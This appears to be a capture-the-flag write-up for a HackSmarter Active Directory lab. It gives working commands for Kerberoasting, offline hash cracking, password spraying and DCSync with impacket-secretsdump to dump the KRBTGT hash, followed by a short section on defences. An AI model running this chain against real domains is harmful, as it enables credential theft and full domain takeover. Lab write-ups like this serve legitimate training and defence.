# MartiniAD (Easy) - Active Directory

**HackSmarter lab:** https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take

> **Chain:** Kerberoast a service account -> crack it -> the same password is reused by a privileged account (service <-> human credential reuse) -> that account can replicate directory changes -> DCSync / secretsdump -> the KRBTGT hash (the scored answer).
> Hashes and flags rotate per deployment and are redacted.

## Kerberoast
```
$ impacket-GetUserSPNs $DOMAIN/<user>:'<pw>' -dc-ip $DC -request    # request TGS for SPN accounts
$ hashcat -m 13100 roast.tgs rockyou.txt                           # -> <service-pw>
```

## Credential reuse -> privileged account
Spray the cracked service password across the domain users: a human/admin account reuses it.
```
$ nxc smb $DC -u users.txt -p '<service-pw>' --continue-on-success  # -> a privileged account
```

## DCSync -> KRBTGT
If the reused account can replicate (or you have reached an account with DCSync rights), pull the
directory secrets:
```
$ impacket-secretsdump $DOMAIN/<priv-user>:'<service-pw>'@$DC
# krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<KRBTGT-NT-hash-redacted>:::
```

**The scored answer is the KRBTGT *NT* hash** - the 32-hex value (the field after the LM hash), NOT
the 64-hex AES256 key that `secretsdump` also prints lower down. A common mistake is submitting the
AES256 key; submit the RC4/NT hash.

## Why it works
- Kerberoasting trades an SPN + any domain creds for an offline-crackable service ticket.
- Reusing a service password on a privileged human account collapses the separation entirely.
- An account that can replicate directory changes is effectively Domain Admin (DCSync yields KRBTGT,
  enabling golden tickets).

## Defence
- Long random service-account passwords or gMSA (Kerberoast becomes infeasible).
- No password reuse between service and privileged accounts.
- Restrict `DS-Replication-Get-Changes*` to domain controllers only; rotate KRBTGT (twice) if exposed.
